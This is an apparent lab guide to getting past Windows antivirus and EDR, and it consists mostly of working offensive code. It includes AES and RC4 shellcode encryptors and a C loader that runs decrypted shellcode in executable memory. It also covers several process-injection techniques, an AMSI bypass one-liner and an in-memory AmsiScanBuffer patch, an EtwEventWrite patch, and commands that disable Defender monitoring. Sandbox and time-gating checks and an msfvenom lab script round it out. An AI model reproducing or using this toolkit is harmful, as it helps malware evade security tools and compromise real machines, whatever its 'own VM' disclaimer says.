# AV/EDR Evasion & Bypass — Lab

## Overview

Modern AV and EDR (CrowdStrike, SentinelOne, Defender, Carbon Black) detect malicious behavior through signatures, heuristics, API hooks, and behavioral analysis. All labs against your **own test environment**.

---

## 1. Understand the Detection Chain

```
Payload → Static Analysis (signatures) → Dynamic Analysis (sandbox) → Behavioral (EDR hooks) → Kernel (ETW, Sysmon)
```

Each layer requires a different bypass.

---

## 2. Static Signature Evasion

### Basic obfuscation

```bash
# Simple XOR encoder
python3 << 'EOF'
shellcode = b"\xfc\x48\x83\xe4\xf0\xe8"  # msfvenom meterpreter
key = 0xAA
encoded = bytes([b ^ key for b in shellcode])
print(f"Original: {shellcode.hex()}")
print(f"Encoded:  {encoded.hex()}")

# Decoder stub
decoder = f"""
void decode(unsigned char* buf, int len) {{
    for (int i = 0; i < len; i++)
        buf[i] ^= {key};
}}
"""
EOF
```

### Encrypt payload at rest

```python
#!/usr/bin/env python3
# encrypt_payload.py
from Crypto.Cipher import AES
import base64

payload = open("shellcode.bin", "rb").read()
key = b"0123456789abcdef"  # 16 bytes
cipher = AES.new(key, AES.MODE_ECB)

# Pad to 16 bytes
pad_len = 16 - (len(payload) % 16)
payload += bytes([pad_len] * pad_len)

encrypted = cipher.encrypt(payload)
encoded = base64.b64encode(encrypted)

print(f"Encrypted + base64: {encoded.decode()}")

# Write as C array
with open("payload.h", "w") as f:
    f.write(f"unsigned char key[] = \"{key.decode()}\";\n")
    f.write(f"unsigned char encrypted[] = \"{encoded.decode()}\";\n")
```

### Shellcode loader with decryption

```c
// loader.c — Decrypt and execute in memory
#include <windows.h>
#include <wincrypt.h>
#include <stdio.h>

unsigned char key[] = "0123456789abcdef";
unsigned char encrypted[] = "BASE64_ENCODED_PAYLOAD";
DWORD encrypted_len = sizeof(encrypted);

void decrypt() {
    HCRYPTPROV hProv;
    HCRYPTKEY hKey;
    
    CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_AES, 0);
    CryptImportKey(hProv, key, 16, 0, 0, &hKey);
    
    // Decrypt in-place
    CryptDecrypt(hKey, 0, TRUE, 0, encrypted, &encrypted_len);
}

void execute() {
    void *exec = VirtualAlloc(0, encrypted_len, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    memcpy(exec, encrypted, encrypted_len);
    ((void(*)())exec)();
}

int main() {
    decrypt();
    execute();
    return 0;
}
```

---

## 3. Process Injection — Bypass Behavioral Detection

### Classic CreateRemoteThread (easily detected)

```c
// Detected by: CreateRemoteThread, VirtualAllocEx, WriteProcessMemory
HANDLE hProcess = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
LPVOID addr = VirtualAllocEx(hProcess, NULL, sizeof(shellcode), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
WriteProcessMemory(hProcess, addr, shellcode, sizeof(shellcode), NULL);
CreateRemoteThread(hProcess, NULL, 0, addr, NULL, 0, NULL);
```

### Indirect syscalls (bypass EDR hooks)

EDR hooks `ntdll.dll` functions. Bypass by calling syscalls directly:

```c
// Fetch syscall numbers dynamically and call them directly
// Skip ntdll entries (which are hooked) and use syscall instruction directly

typedef NTSTATUS(NTAPI* pNtAllocateVirtualMemory)(
    HANDLE, PVOID*, ULONG_PTR, PSIZE_T, ULONG, ULONG
);

// Resolve syscall number from disk copy of ntdll.dll
// Execute: mov eax, SYSCALL_NUMBER; syscall; ret
```

### APC Injection

```c
// Queue an APC to a thread — harder to detect
HANDLE hThread = OpenThread(THREAD_SET_CONTEXT, FALSE, tid);
QueueUserAPC((PAPCFUNC)shellcode_addr, hThread, NULL);
```

### Threadless injection (no CreateRemoteThread)

```c
// Use SetThreadContext to hijack an existing thread
HANDLE hThread = OpenThread(THREAD_SET_CONTEXT | THREAD_GET_CONTEXT | THREAD_SUSPEND_RESUME, FALSE, tid);
SuspendThread(hThread);

CONTEXT ctx;
ctx.ContextFlags = CONTEXT_FULL;
GetThreadContext(hThread, &ctx);

// Write shellcode, modify RIP to point to it
ctx.Rip = (DWORD64)shellcode_addr;
SetThreadContext(hThread, &ctx);
ResumeThread(hThread);
```

---

## 4. AMSI Bypass (Windows)

AMSI (Antimalware Scan Interface) intercepts PowerShell, VBScript, and VBA before execution.

### Patching AMSI

```powershell
# Memory patch AMSI's AmsiScanBuffer to return AMSI_RESULT_CLEAN
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

```c
// C — patch amsi.dll in memory
void BypassAMSI() {
    // Find AmsiScanBuffer address
    LPVOID amsi = GetProcAddress(LoadLibraryA("amsi.dll"), "AmsiScanBuffer");
    
    // Patch: mov eax, 0; ret (return AMSI_RESULT_CLEAN)
    unsigned char patch[] = { 0xB8, 0x00, 0x00, 0x00, 0x00, 0xC3 };
    
    DWORD old;
    VirtualProtect(amsi, sizeof(patch), PAGE_EXECUTE_READWRITE, &old);
    memcpy(amsi, patch, sizeof(patch));
    VirtualProtect(amsi, sizeof(patch), old, &old);
}
```

### Registry-based bypass

```powershell
# Disable Windows Defender real-time monitoring
Set-MpPreference -DisableRealtimeMonitoring $true

# Add exclusion
Set-MpPreference -ExclusionPath "C:\Users\Public\"
```

---

## 5. ETW Bypass (Windows)

ETW (Event Tracing for Windows) is the backbone of EDR telemetry.

```c
// Patch EtwEventWrite to do nothing
void BypassETW() {
    LPVOID etw = GetProcAddress(LoadLibraryA("ntdll.dll"), "EtwEventWrite");
    
    // Simple ret (return immediately)
    unsigned char patch[] = { 0xC3 };  // ret
    
    DWORD old;
    VirtualProtect(etw, sizeof(patch), PAGE_EXECUTE_READWRITE, &old);
    memcpy(etw, patch, sizeof(patch));
    VirtualProtect(etw, sizeof(patch), old, &old);
}
```

---

## 6. Sandbox Detection

```c
// Detect if running in a sandbox/VM
int IsSandboxed() {
    // Check number of CPUs (sandboxes have 1-2)
    SYSTEM_INFO sys;
    GetSystemInfo(&sys);
    if (sys.dwNumberOfProcessors < 2) return 1;
    
    // Check RAM size
    MEMORYSTATUSEX mem;
    mem.dwLength = sizeof(mem);
    GlobalMemoryStatusEx(&mem);
    if (mem.ullTotalPhys < 2LL * 1024 * 1024 * 1024) return 1;  // < 2GB
    
    // Check disk size
    ULARGE_INTEGER free, total;
    GetDiskFreeSpaceEx("C:\\", &free, &total, NULL);
    if (total.QuadPart < 30LL * 1024 * 1024 * 1024) return 1;  // < 30GB
    
    // Check for analysis tools
    if (GetModuleHandle("sbiedll.dll")) return 1;  // Sandboxie
    if (GetModuleHandle("vmtools.dll")) return 1;  // VMware
    
    // Check common VM artifacts
    char* vm_macs[] = { "00:05:69", "00:0C:29", "00:50:56", "00:1C:42" };
    // Check MAC prefix
    
    return 0;
}
```

### Time-based evasion

```c
// Delay execution — sandboxes have limited run time
void SleepJitter() {
    // Random sleep between 5-15 minutes
    srand(GetTickCount());
    int minutes = 5 + (rand() % 10);
    Sleep(minutes * 60 * 1000);
}

// Only execute on specific day/time
void TimeGate() {
    SYSTEMTIME st;
    GetSystemTime(&st);
    if (st.wDayOfWeek != 2) return;  // Only Tuesday
    if (st.wHour < 9 || st.wHour > 17) return;  // Work hours only
}
```

---

## 7. Call Stack Spoofing

EDR checks the call stack to see if a syscall came from our injected code vs legitimate code.

```c
// Spoof the return address to appear as legitimate ntdll code
// Requires manually walking and modifying the stack
// Simplified: use ROP to return to a legitimate ntdll address

// Alternative — return address flipping: 
// After syscall, restore original return address before EDR checks
```

---

## 8. Shellcode Encryption with RC4

```python
#!/usr/bin/env python3
# shellcode_encryptor.py
import sys

def rc4(key, data):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    
    i = j = 0
    out = []
    for byte in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(byte ^ S[(S[i] + S[j]) % 256])
    return bytes(out)

# msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o calc.bin
shellcode = open("calc.bin", "rb").read()
key = b"AVBy4ssK3y!"

encrypted = rc4(key, shellcode)
print(f"unsigned char key[] = \"{key.decode()}\";")
print(f"unsigned char encrypted[] = {{ {','.join(hex(b) for b in encrypted)} }};")
print(f"int encrypted_len = {len(encrypted)};")
```

---

## 9. Full Lab Script

```bash
#!/bin/bash
# AV/EDR evasion lab

echo "========================================="
echo "AV/EDR Evasion Lab"
echo "========================================="
echo "WARNING: Test on your own VM only"
echo ""

# 1. Generate test payload
echo "[1] Generating test shellcode..."
msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o /tmp/calc.bin 2>/dev/null
echo "  Created /tmp/calc.bin ($(wc -c < /tmp/calc.bin) bytes)"

# 2. Encrypt payload
echo ""
echo "[2] Encrypting shellcode..."
python3 << 'EOF'
import sys
sys.path.insert(0, '/tmp')

# RC4 encryption
def rc4(key, data):
    S = list(range(256))
    j = 0
    for i in range(256):
        j = (j + S[i] + key[i % len(key)]) % 256
        S[i], S[j] = S[j], S[i]
    i = j = 0
    out = []
    for byte in data:
        i = (i + 1) % 256
        j = (j + S[i]) % 256
        S[i], S[j] = S[j], S[i]
        out.append(byte ^ S[(S[i] + S[j]) % 256])
    return bytes(out)

shellcode = open("/tmp/calc.bin", "rb").read()
key = b"t3stK3y!"
encrypted = rc4(key, shellcode)
print(f"  Encrypted: {len(encrypted)} bytes, key: {key.decode()}")
print(f"  First bytes: {' '.join(hex(b) for b in encrypted[:16])}")
EOF

# 3. Check detection rate
echo ""
echo "[3] Checking detection (if VirusTotal CLI available):"
if command -v vt &>/dev/null; then
    echo "  Upload to VirusTotal for analysis"
else
    echo "  Use: vt scan file /tmp/calc.bin"
    echo "  Or upload to https://antiscan.me"
fi

# 4. AMSI bypass example
echo ""
echo "[4] AMSI bypass (PowerShell):"
echo '  [Ref].Assembly.GetType("System.Management.Automation.AmsiUtils").GetField("amsiInitFailed","NonPublic,Static").SetValue($null,$true)'

echo ""
echo "[+] Lab complete."
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `msfvenom` | Payload generation |
| `Veil` / `Shellter` | Automated AV evasion |
| `Donut` | Load .NET assemblies from shellcode |
| `ScareCrow` | Loader generation (bypass Defender) |
| `Ekkko` | PE to shellcode converter |
| `PE-Sieve` | Detect process injection |
| `API Monitor` | Monitor API calls for hooks |

---

## Defense Notes

- **Modern EDR** (CrowdStrike, SentinelOne) uses behavioral + ML + kernel callbacks — harder to bypass than signature-based AV
- **Sysmon + ETW** provides deep telemetry — patching ETW requires kernel access
- **Indirect syscalls** bypass userland hooks but kernel callbacks still fire
- **The best evasion is operational:**
  - Use signed binaries (LOLBins)
  - Use PowerShell without AMSI (or .NET)
  - Blend in with normal traffic patterns
- After this lab: check your own Defender with `Get-MpComputerStatus | select AM*
